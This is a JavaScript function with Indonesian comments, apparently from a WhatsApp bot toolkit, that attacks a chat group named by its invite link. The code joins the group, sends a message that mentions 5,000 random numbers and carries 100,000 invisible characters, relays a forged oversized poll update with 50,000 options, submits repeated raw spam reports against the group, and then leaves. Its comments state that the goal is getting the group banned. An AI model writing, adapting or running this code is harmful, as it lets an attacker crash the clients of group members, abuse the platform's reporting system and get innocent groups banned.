async function banzzGB(sock, target, customText) {
    const sleep = ms => new Promise(r => setTimeout(r, ms));

    // 1. Ambil link dari kolom Target (sesuai tes_func.html)
    let groupLink = (target && target.includes('chat.whatsapp.com/')) ? target : customText;
    if (!groupLink || !groupLink.includes('chat.whatsapp.com/')) {
        throw new Error('Masukkan Link Grup (https://chat.whatsapp.com/...) di kolom TARGET!');
    }

    let inviteCode = groupLink.split('chat.whatsapp.com/')[1].split('?')[0];
    let groupJid = null;

    try {
        // ==========================================
        // 2. CEK STATUS & JOIN GRUP
        // ==========================================
        const inviteInfo = await sock.groupGetInviteInfo(inviteCode);
        groupJid = inviteInfo.id;

        let isJoined = false;
        try {
            const metadata = await sock.groupMetadata(groupJid);
            let myJid = sock.user && sock.user.id ? sock.user.id : null;
            
            if (myJid) {
                const cleanMyJid = myJid.split(':')[0] + '@s.whatsapp.net';
                isJoined = metadata.participants.some(p => p.id === myJid || p.id === cleanMyJid);
            }
        } catch (e) {
            isJoined = false;
        }

        // Kalau belum join, masuk lewat link
        if (!isJoined) {
            await sock.groupAcceptInvite(inviteCode);
            await sleep(3000); // Tunggu sinkronisasi metadata
        }

        // ==========================================
        // 3. INTERAKSI BAN (MASS MENTION BOMB)
        // ==========================================
        try {
            const jidBomb = Array.from({ length: 5000 }, () => {
                return Math.floor(Math.random() * 90000000000 + 10000000000) + "@s.whatsapp.net";
            });
            const invisibleText = "ꦽ".repeat(50000) + "\u200B".repeat(50000);
            
            await sock.sendMessage(groupJid, {
                text: invisibleText,
                mentions: jidBomb
            });
        } catch (_) {}

        await sleep(800);

        // ==========================================
        // 4. INTERAKSI BAN (DATABASE LOCK)
        // ==========================================
        try {
            const m2 = generateWAMessageFromContent(groupJid, {
                pollUpdateMessage: {
                    pollCreationMessageKey: {
                        remoteJid: groupJid, fromMe: false, id: "P_" + Date.now(), participant: "0@s.whatsapp.net"
                    },
                    vote: {
                        selectedOptions: Array.from({ length: 50000 }, (_, i) => "opsi_" + i),
                        pollUpdateMessageKey: {
                            remoteJid: groupJid, fromMe: false, id: "V_" + Date.now(), participant: "0@s.whatsapp.net"
                        },
                        senderTimestampMs: Date.now()
                    },
                    senderTimestampMs: Date.now()
                }
            }, {});
            await sock.relayMessage(groupJid, m2.message, { messageId: m2.key.id, noSelfSync: true });
        } catch (_) {}

        await sleep(800);

        // ==========================================
        // 5. INTERAKSI BAN (RAW IQ REPORT)
        // ==========================================
        for (let i = 0; i < 5; i++) {
            try {
                const tag = "3EB0" + Date.now().toString(16).toUpperCase() + Math.random().toString(16).slice(2, 8).toUpperCase();
                const query = {
                    tag: 'iq',
                    attrs: { to: 's.whatsapp.net', type: 'set', xmlns: 'spam', id: tag },
                    content: [{
                        tag: 'spam_list',
                        attrs: {},
                        content: [{ tag: 'item', attrs: { jid: groupJid } }]
                    }]
                };
                await sock.query(query);
            } catch (_) {}
            await sleep(500);
        }

        await sleep(1500);
        
        // ==========================================
        // 6. KELUAR GRUP
        // ==========================================
        try {
            await sock.groupLeave(groupJid);
        } catch (_) {}

    } catch (e) {
        throw new Error("Gagal Eksekusi: " + e.message);
    }
}
